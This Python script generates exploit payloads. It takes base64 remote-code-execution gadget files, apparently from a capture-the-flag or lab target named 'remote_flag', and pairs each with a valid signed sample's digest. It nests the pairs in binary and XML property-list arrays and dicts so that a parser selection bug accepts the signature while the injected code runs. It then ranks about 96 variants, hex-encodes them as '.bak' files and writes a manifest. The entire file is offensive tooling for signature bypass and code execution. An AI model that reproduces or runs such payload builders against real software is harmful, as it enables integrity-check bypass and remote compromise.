#!/usr/bin/env python3
"""Build a compact queue for property-list inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import plistlib
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-plist-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def ranked_files() -> list[Path]:
    def value(path: Path) -> tuple[int, int, str]:
        name = path.stem.replace(".b64", "")
        score = 0
        if "subprocess_getoutput" in name:
            score += 100
        if "manual_noeval" in name:
            score += 80
        if "flagonly" in name:
            score += 60
        if name.startswith("p0_"):
            score += 40
        if "_state" in name:
            score += 25
        return (-score, len(path.read_bytes()), name)

    return sorted(latest_b64_files(), key=value)[:80]


def plist_dump(obj: Any, fmt_name: str) -> bytes:
    fmt = plistlib.FMT_BINARY if fmt_name == "binary" else plistlib.FMT_XML
    return plistlib.dumps(obj, fmt=fmt, sort_keys=False)


def field_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, Any]]:
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    valid_text_inner = valid_inner.decode("ascii")
    rce_text_inner = rce_inner.decode("ascii")
    rows: list[tuple[str, str, str, str, Any]] = []
    fieldsets = [
        ("save_digest", "save", "digest"),
        ("payload_sig", "payload", "sig"),
        ("data_hash", "data", "hash"),
    ]

    for fieldset, payload_key, digest_key in fieldsets:
        valid_str = {payload_key: valid_b64.decode("ascii"), digest_key: valid_digest.decode("ascii")}
        rce_str = {payload_key: rce_b64.decode("ascii"), digest_key: valid_digest.decode("ascii")}
        valid_data = {payload_key: valid_b64, digest_key: valid_digest.decode("ascii")}
        rce_data = {payload_key: rce_b64, digest_key: valid_digest.decode("ascii")}
        valid_inner_str = {"body": valid_text_inner}
        rce_inner_str = {"body": rce_text_inner}
        valid_inner_data = {"body": valid_inner}
        rce_inner_data = {"body": rce_inner}

        patterns = [
            ("array_valid_then_rce", "split_fields_str", [valid_str, rce_str]),
            ("array_rce_then_valid", "split_fields_str", [rce_str, valid_str]),
            ("array_valid_then_rce_data", "split_fields_data", [valid_data, rce_data]),
            ("array_rce_then_valid_data", "split_fields_data", [rce_data, valid_data]),
            ("dict_entries_valid_then_rce", "split_fields_str", {"entries": [valid_str, rce_str]}),
            ("dict_entries_rce_then_valid", "split_fields_str", {"entries": [rce_str, valid_str]}),
            (
                "dict_current_next_active_next",
                "split_fields_str",
                {"current": valid_str, "next": rce_str, "active": "next"},
            ),
            (
                "dict_next_current_active_current",
                "split_fields_str",
                {"next": rce_str, "current": valid_str, "active": "current"},
            ),
            (
                "dict_current_next_data_active_next",
                "split_fields_data",
                {"current": valid_data, "next": rce_data, "active": "next"},
            ),
            (
                "dict_records_index_active",
                "split_fields_str",
                {"records": [{"name": "valid", **valid_str}, {"name": "rce", **rce_str}], "active": 1},
            ),
            (
                "dict_payloads_array_active_next",
                "split_fields_str",
                {"payloads": {"current": valid_str, "next": rce_str}, "active": "payloads.next"},
            ),
            (
                "dict_payloads_array_active_current",
                "split_fields_str",
                {"payloads": {"next": rce_str, "current": valid_str}, "active": "current"},
            ),
            ("inner_array_valid_then_rce", "full_inner_str", [valid_inner_str, rce_inner_str]),
            ("inner_array_rce_then_valid", "full_inner_str", [rce_inner_str, valid_inner_str]),
            ("inner_array_valid_then_rce_data", "full_inner_data", [valid_inner_data, rce_inner_data]),
            ("inner_array_rce_then_valid_data", "full_inner_data", [rce_inner_data, valid_inner_data]),
            (
                "inner_dict_current_next_active_next",
                "full_inner_str",
                {"current": valid_inner_str, "next": rce_inner_str, "active": "next"},
            ),
            (
                "inner_dict_next_current_active_current",
                "full_inner_str",
                {"next": rce_inner_str, "current": valid_inner_str, "active": "current"},
            ),
            (
                "inner_dict_current_next_data_active_next",
                "full_inner_data",
                {"current": valid_inner_data, "next": rce_inner_data, "active": "next"},
            ),
        ]
        rows.extend((pattern, fieldset, value_type, "object", obj) for pattern, value_type, obj in patterns)

    rows.extend(
        [
            ("raw_full_inner_array_valid_then_rce", "raw_inner", "string", "raw", [valid_text_inner, rce_text_inner]),
            ("raw_full_inner_array_rce_then_valid", "raw_inner", "string", "raw", [rce_text_inner, valid_text_inner]),
            ("raw_full_inner_array_valid_then_rce_data", "raw_inner", "data", "raw", [valid_inner, rce_inner]),
            ("raw_full_inner_array_rce_then_valid_data", "raw_inner", "data", "raw", [rce_inner, valid_inner]),
            (
                "raw_full_inner_dict_active_next",
                "raw_inner",
                "string",
                "raw",
                {"current": valid_text_inner, "next": rce_text_inner, "active": "next"},
            ),
            (
                "raw_full_inner_dict_active_current",
                "raw_inner",
                "string",
                "raw",
                {"next": rce_text_inner, "current": valid_text_inner, "active": "current"},
            ),
            (
                "raw_full_inner_dict_data_active_next",
                "raw_inner",
                "data",
                "raw",
                {"current": valid_inner, "next": rce_inner, "active": "next"},
            ),
        ]
    )
    return rows


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    fmt_name = str(rec.get("plist_format", ""))
    value_type = str(rec.get("value_type", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "records_index_active" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if fmt_name == "binary":
        value += 30
    if fmt_name == "xml":
        value += 15
    if "full_inner" in pattern or value_type.startswith("full_inner") or str(rec.get("fieldset")) == "raw_inner":
        value += 25
    if "data" in value_type or pattern.endswith("_data") or "_data_" in pattern:
        value += 15
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"format:{rec.get('plist_format')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_type:{rec.get('value_type')}",
        f"container:{rec.get('container_style')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    candidates: list[dict[str, Any]] = []

    for variant_path in ranked_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_type, container_style, obj in field_records(valid_b64, valid_digest, rce_b64):
            for fmt_name in ("binary", "xml"):
                inner = plist_dump(obj, fmt_name)
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_plist_{fmt_name}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_plist",
                        "rce_variant": variant_name,
                        "plist_format": fmt_name,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "value_type": value_type,
                        "container_style": container_style,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE material are embedded in XML/binary property-list arrays, dicts, data blobs, and active current/next records to target plist parser selection bugs",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_plist_rank"] = idx
        rec["inner_plist_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"formats": {}, "patterns": {}, "fieldsets": {}, "value_types": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("formats", str(rec.get("plist_format"))),
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_types", str(rec.get("value_type"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
